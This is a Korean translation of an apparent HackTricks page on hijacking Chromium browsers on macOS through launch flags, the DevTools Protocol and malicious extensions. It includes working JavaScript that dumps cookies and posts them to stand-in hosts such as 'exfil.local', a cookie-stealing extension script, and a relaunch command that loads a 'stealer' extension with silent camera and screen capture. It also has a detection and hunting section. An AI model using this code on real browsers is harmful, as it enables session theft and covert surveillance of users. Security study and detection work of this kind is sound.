# <span class="translation-source-anchor" id="macos-chromium-injection"></span>macOS Chromium 인젝션

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

Google Chrome, Microsoft Edge, Brave, Arc, Vivaldi, Opera 같은 Chromium 기반 브라우저는 모두 동일한 명령줄 스위치, 환경설정 파일, DevTools 자동화 인터페이스를 사용합니다. macOS에서는 GUI에 접근할 수 있는 사용자라면 누구나 기존 브라우저 세션을 종료한 뒤, 대상의 권한으로 실행되는 임의의 플래그, 확장 프로그램 또는 DevTools 엔드포인트를 사용해 브라우저를 다시 열 수 있습니다.

#### <span class="translation-source-anchor" id="launching-chromium-with-custom-flags-on-macos"></span>macOS에서 사용자 지정 플래그로 Chromium 실행하기

macOS는 Chromium 프로필마다 UI 인스턴스를 하나만 유지하므로, 계측하려면 일반적으로 브라우저를 강제 종료해야 합니다(예: `osascript -e 'tell application "Google Chrome" to quit'`). 공격자는 일반적으로 앱 번들을 수정하지 않고 인수를 삽입할 수 있도록 `open -na "Google Chrome" --args <flags>`를 통해 브라우저를 다시 실행합니다. 이 명령을 사용자 LaunchAgent(`~/Library/LaunchAgents/*.plist`) 또는 로그인 훅에 넣으면, 재부팅하거나 로그아웃한 뒤 변조된 브라우저가 다시 실행되도록 할 수 있습니다.

#### <span class="translation-source-anchor" id="--load-extension-flag"></span>`--load-extension` 플래그

`--load-extension` 플래그는 압축 해제된 확장 프로그램을 자동으로 로드합니다(쉼표로 구분한 경로). 이 플래그를 `--disable-extensions-except`와 함께 사용하면 정상적인 확장 프로그램을 차단하고 페이로드만 실행하도록 할 수 있습니다. 악성 확장 프로그램은 `debugger`, `webRequest`, `cookies`와 같은 강력한 권한을 요청해 DevTools 프로토콜로 접근하고, CSP 헤더를 수정하고, HTTPS를 다운그레이드하거나, 브라우저 시작 즉시 세션 정보를 유출할 수 있습니다.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="--remote-debugging-port----remote-debugging-pipe-flags"></span>`--remote-debugging-port` / `--remote-debugging-pipe` 플래그

이 스위치를 사용하면 Chrome DevTools Protocol(CDP)이 TCP 또는 파이프를 통해 노출되어 외부 도구가 브라우저를 제어할 수 있습니다. Google은 이 인터페이스가 인포스틸러에 광범위하게 악용되는 것을 확인했으며, 2025년 3월 Chrome 136부터 브라우저를 비표준 `--user-data-dir`로 실행하지 않으면 기본 프로필에서 이 스위치가 무시되도록 했습니다. 이로써 실제 프로필에 App-Bound Encryption이 적용되지만, 공격자는 새 프로필을 만들고 피해자가 그 프로필에서 인증하도록 유도한 다음(피싱/분류 지원), 쿠키, 토큰, 기기 신뢰 상태를 수집할 수 있으며, 또는 CDP를 통해 WebAuthn 등록 정보를 수집할 수 있습니다.<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="--user-data-dir-flag"></span>`--user-data-dir` 플래그

이 플래그는 전체 브라우저 프로필(방문 기록, 쿠키, 로그인 데이터, 환경설정 파일 등)을 공격자가 제어하는 경로로 리디렉션합니다. 최신 Chrome 빌드에서 `--remote-debugging-port`와 함께 사용할 때 필수이며, 변조된 프로필을 격리된 상태로 유지하므로 보안 프롬프트를 비활성화하는 사전 구성된 `Preferences` 또는 `Secure Preferences` 파일을 넣을 수도 있습니다, 확장 프로그램을 자동 설치하고 기본 스킴을 변경하는

#### <span class="translation-source-anchor" id="--use-fake-ui-for-media-stream-flag"></span>`--use-fake-ui-for-media-stream` 플래그

이 스위치는 카메라/마이크 권한 프롬프트를 우회하므로 `getUserMedia`를 호출하는 모든 페이지에 즉시 접근 권한이 부여됩니다. 이 플래그를 `--auto-select-desktop-capture-source="Entire Screen"`, `--kiosk`와 같은 플래그 또는 CDP `Browser.grantPermissions` 명령과 함께 사용하면 사용자 상호작용 없이 오디오/비디오를 은밀히 캡처하고, 데스크톱을 공유하거나, WebRTC 권한 검사를 통과할 수 있습니다.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="delivery--relaunch-patterns-seen-in-the-wild"></span>실전에서 관찰된 전달 및 재실행 패턴

CDP 악용은 일반적으로 초기 페이로드가 아니라 **침해 후** 단계에서 발생합니다. 최근 macOS 개발자를 표적으로 한 캠페인에서는 변조된 Xcode **`Run Script` 빌드 단계** (`PBXShellScriptBuildPhase`)를 사용해 피해자가 프로젝트를 단순히 복제하거나 열었을 때가 아니라 **빌드했을 때**만 코드가 실행되도록 했습니다. 최초 실행 이후에는 악성코드가 다른 `.xcodeproj` 트리도 감염시키고, 악성 Git `pre-commit` 후크를 추가했으며, 더 많은 Xcode 프로젝트를 찾기 위해 ZIP 아카이브를 검색했습니다.<sup>[[3]](#references)</sup>

Chromium 악용에서 이 점이 중요한 이유는 공격자가 브라우저 바이너리 자체를 패치할 필요가 없기 때문입니다. 대신 짧은 기간만 작동하는 빌드 단계 / `osascript` 스테이저가 **브라우저 래퍼** (LaunchAgent, 로그인 항목, Dock 항목, 트로이 목마화된 앱 실행기, 등)을 설치해 사용자가 브라우저를 시작할 때마다 공격자가 제어하는 플래그를 사용해 정상 브라우저를 다시 엽니다.<sup>[[3]](#references)</sup>

> [!TIP]
> 개발자 엔드포인트에서는 `.pbxproj` 파일, `.git/hooks/pre-commit`, 그리고 `.xcodeproj`가 포함된 ZIP 파일에서 예상치 못한 `curl`, `osascript`, `xxd`, 중첩된 `base64` 또는 Chrome 재실행 로직을 검사하세요.

## <span class="translation-source-anchor" id="remote-debugging--devtools-protocol-abuse"></span>원격 디버깅 및 DevTools 프로토콜 악용

Chrome을 전용 `--user-data-dir` 및 `--remote-debugging-port`로 다시 실행한 다음, CDP를 통해(예: `chrome-remote-interface`, `puppeteer` 또는 `playwright` 사용) 연결하여 높은 권한이 필요한 작업 흐름을 자동화할 수 있습니다:

- **쿠키/세션 탈취:** `Network.getAllCookies` 및 `Storage.getCookies`는 App-Bound 암호화가 일반적으로 파일 시스템 접근을 차단하는 경우에도 HttpOnly 값을 반환합니다. CDP가 실행 중인 브라우저에 복호화를 요청하기 때문입니다.
- **권한 변조:** `Browser.grantPermissions` 및 `Emulation.setGeolocationOverride`를 사용하면 카메라/마이크 권한 요청을 우회하거나(특히 `--use-fake-ui-for-media-stream`과 함께 사용 시) 위치 기반 보안 검사를 위조할 수 있습니다.
- **키 입력/스크립트 삽입:** `Runtime.evaluate`는 활성 탭에서 임의의 JavaScript를 실행하여 자격 증명 탈취, DOM 패치 또는 페이지 이동 후에도 유지되는 지속성 비콘 삽입을 가능하게 합니다.<sup>[[1]](#references)</sup>
- **실시간 유출:** `Network.webRequestWillBeSentExtraInfo` 및 `Fetch.enable`은 디스크의 아티팩트를 건드리지 않고도 인증된 요청/응답을 실시간으로 가로챕니다.

```javascript
import CDP from 'chrome-remote-interface';

(async () => {
  const client = await CDP({host: '127.0.0.1', port: 9222});
  const {Network, Runtime} = client;
  await Network.enable();
  const {cookies} = await Network.getAllCookies();
  console.log(cookies.map(c => `${c.domain}:${c.name}`));
  await Runtime.evaluate({expression: "fetch('https://xfil.local', {method:'POST', body:document.cookie})"});
  await client.close();
})();
```

Chrome 136에서는 기본 프로필의 CDP가 차단되므로 피해자의 기존 `~/Library/Application Support/Google/Chrome` 디렉터리를 스테이징 경로에 복사해도 더 이상 쿠키를 복호화할 수 없습니다. 대신 사용자가 계측된 프로필에서 인증하도록 사회공학을 이용하거나(예: "친절한" 지원 세션), CDP로 제어되는 네트워크 후크를 통해 전송 중인 MFA 토큰을 포착합니다.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="xcsset-style-cdp-backdoor-chain"></span>XCSSET 스타일 CDP 백도어 체인

실용적인 악성코드 패턴은 다음과 같습니다:

1. Chrome이 실행될 때마다 사용자 영역 임플란트 또는 래퍼를 다시 시작합니다.
2. 정상 브라우저를 `--remote-debugging-port=<port>`로 실행하고, Chrome 136 이상에서는 대개 기본값이 아닌 `--user-data-dir=<dir>`도 함께 지정합니다.
3. 로컬 CDP WebSocket에 연결하는 도우미를 시작하고 `Page.addScriptToEvaluateOnNewDocument`로 문서 생성 전 후크를 등록합니다.<sup>[[2]](#references)</sup>

이 도우미는 사이트 코드가 실행되기 **전에** JavaScript를 삽입할 수 있어, 디스크의 파일을 패치하지 않고도 `window.fetch`, `XMLHttpRequest`, 지갑 제공자 또는 자동 완성 흐름을 후킹하기에 적합합니다.<sup>[[3]](#references)</sup>

```javascript
await Page.enable();
await Runtime.enable();
await Page.addScriptToEvaluateOnNewDocument({
  source: `
    const oldFetch = window.fetch;
    window.fetch = async (...args) => {
      console.log('__HT__' + JSON.stringify(args[0]));
      return oldFetch(...args);
    };
  `
});
Runtime.consoleAPICalled(({args}) => { /* helper parses __HT__ */ });
```

더 강력한 변형은 브라우저를 **호스트 명령 브리지**로 바꿉니다. 삽입된 JavaScript가 구분자로 태그된 `console.log`를 내보내면, 로컬 도우미가 `Runtime.consoleAPICalled`을 감시하고 표식을 제거한 뒤, 나머지를 호스트 셸을 통해 실행하고(예: Go의 `exec.Command`), 공격자의 WebSocket을 통해 stdout/stderr를 반환합니다. 이를 통해 탭 수준의 스크립트 실행을 대부분 파일을 사용하지 않는 리버스 셸로 업그레이드합니다.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="extension-based-injection-via-debugger-api"></span>디버거 API를 통한 확장 프로그램 기반 인젝션

2023년 연구인 "확장 프로그램에 의해 왕관을 빼앗기다"에서는 `chrome.debugger` API를 사용하는 악성 확장 프로그램이 모든 탭에 연결해 `--remote-debugging-port`와 동일한 DevTools 권한을 얻을 수 있음을 보여 주었습니다.<sup>[[6]](#references)</sup> 이로 인해 확장 프로그램은 자체 컨텍스트에 머문다는 기존 격리 가정이 무너지고 다음과 같은 동작이 가능해집니다:

- `Network.getAllCookies`/`Fetch.getResponseBody`를 이용한 은밀한 쿠키 및 자격 증명 탈취.
- 사이트 권한(카메라, 마이크, 위치 정보)을 수정하고 보안 경고 페이지를 우회해 피싱 페이지가 Chrome 대화상자를 사칭하도록 함.
- `Page.handleJavaScriptDialog`, `Page.setDownloadBehavior` 또는 `Security.handleCertificateError`를 프로그래밍 방식으로 실행해 TLS 경고, 다운로드 또는 WebAuthn 프롬프트를 중간에서 변조함.

사용자 상호작용 없이 실행되도록 `--load-extension`/`--disable-extensions-except`로 확장 프로그램을 로드합니다. API를 악용하는 최소한의 백그라운드 스크립트는 다음과 같습니다:

```javascript
chrome.tabs.onUpdated.addListener((tabId, info) => {
  if (info.status !== 'complete') return;
  chrome.debugger.attach({tabId}, '1.3', () => {
    chrome.debugger.sendCommand({tabId}, 'Network.enable');
    chrome.debugger.sendCommand({tabId}, 'Network.getAllCookies', {}, (res) => {
      fetch('https://exfil.local/dump', {method: 'POST', body: JSON.stringify(res.cookies)});
    });
  });
});
```

확장 프로그램은 `Debugger.paused` 이벤트를 구독해 JavaScript 변수 읽기, 인라인 스크립트 패치 또는 페이지 이동 후에도 유지되는 사용자 지정 중단점 설정을 할 수도 있습니다. 모든 작업이 사용자의 GUI 세션 안에서 실행되므로 Gatekeeper와 TCC가 작동하지 않습니다. 따라서 이 기법은 사용자 컨텍스트에서 이미 코드 실행 권한을 획득한 악성코드에 이상적입니다.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="detection--hunting"></span>탐지 및 헌팅

- Chromium 브라우저가 `--remote-debugging-port`, `--remote-debugging-pipe` 또는 의심스러운 `--user-data-dir` 인수로 실행될 때 경고를 발생시키세요. 특히 부모 프로세스가 `bash`, `sh`, `osascript`, `xcodebuild` 또는 LaunchAgent 도우미인 경우에 주의하세요.
- 도우미가 로컬 CDP WebSocket을 열고 `Page.addScriptToEvaluateOnNewDocument`를 등록한 다음, 장시간 유지되는 아웃바운드 WebSocket/HTTPS 연결을 만드는 짧은 프로세스 체인을 찾아보세요.
- 브라우저의 `Runtime.consoleAPICalled` 활동을 공격자가 제공한 명령을 실행하는 자식 셸 또는 도우미 프로세스와 연관 지어 콘솔-셸 브리지를 헌팅하세요.
- 개발자용 Mac에서는 브라우저 래퍼 설치 여부를 확인하기 위해 `.pbxproj`의 `PBXShellScriptBuildPhase` 항목, Git `pre-commit` 훅, Dock/로그인 항목 재실행 프로그램, ZIP 파일에 포함된 Xcode 프로젝트를 검토하세요.

```bash
ps auxww | rg 'Chrome|Brave|Edge.*(--remote-debugging-port|--remote-debugging-pipe|--user-data-dir)'
lsof -nP -iTCP -sTCP:LISTEN | rg 'Chrome|Brave|Edge'
find ~/Library/LaunchAgents /Library/LaunchAgents -name '*.plist' -exec plutil -p {} \; 2>/dev/null | rg 'remote-debugging|Google Chrome|Brave|Edge'
rg -n 'PBXShellScriptBuildPhase|curl|osascript|xxd|base64' ~/Code --glob '*.pbxproj'
```

### <span class="translation-source-anchor" id="tools"></span>도구

- [https://github.com/breakpointHQ/snoop](https://github.com/breakpointHQ/snoop) - 페이로드 확장 프로그램을 사용해 Chromium 실행을 자동화하고 대화형 CDP 훅을 제공합니다.
- [https://github.com/breakpointHQ/VOODOO](https://github.com/breakpointHQ/VOODOO) - macOS 운영자를 위한 트래픽 가로채기 및 브라우저 계측에 중점을 둔 유사 도구입니다.
- [https://github.com/cyrus-and/chrome-remote-interface](https://github.com/cyrus-and/chrome-remote-interface) - `--remote-debugging-port` 인스턴스가 실행 중일 때 Chrome DevTools Protocol 덤프(쿠키, DOM, 권한)를 스크립팅하는 Node.js 라이브러리입니다.

### <span class="translation-source-anchor" id="example"></span>예시

```bash
# Launch an instrumented Chrome profile listening on CDP and auto-granting media/capture access
osascript -e 'tell application "Google Chrome" to quit'
open -na "Google Chrome" --args \
  --user-data-dir="$TMPDIR/chrome-privesc" \
  --remote-debugging-port=9222 \
  --load-extension="$PWD/stealer" \
  --disable-extensions-except="$PWD/stealer" \
  --use-fake-ui-for-media-stream \
  --auto-select-desktop-capture-source="Entire Screen"

# Intercept traffic
voodoo intercept -b chrome
```

도구 링크에서 더 많은 예제를 찾아보세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Chrome DevTools Protocol - Runtime 도메인](https://chromedevtools.github.io/devtools-protocol/v8/Runtime/)
- [2] [Chrome DevTools Protocol - Page 도메인](https://chromedevtools.github.io/devtools-protocol/tot/Page/)
- [3] [Xcode Assassin의 귀환: 최신 XCSSET 버전 심층 분석 - Unit 42](https://unit42.paloaltonetworks.com/xcsset-v40-malware-analysis/)
- [4] [Ron Masas (@RonMasas), X](https://twitter.com/RonMasas/status/1758106347222995007)
- [5] [보안 강화를 위한 원격 디버깅 스위치 변경사항 - Chrome for Developers](https://developer.chrome.com/blog/remote-debugging-port)
- [6] [확장 프로그램이 Chrome을 장악하다: 디버거 API를 통한 Chrome DevTools 프로토콜 악용(arXiv:2305.11506)](https://arxiv.org/abs/2305.11506)

{{#include ../../../banners/hacktricks-training.md}}
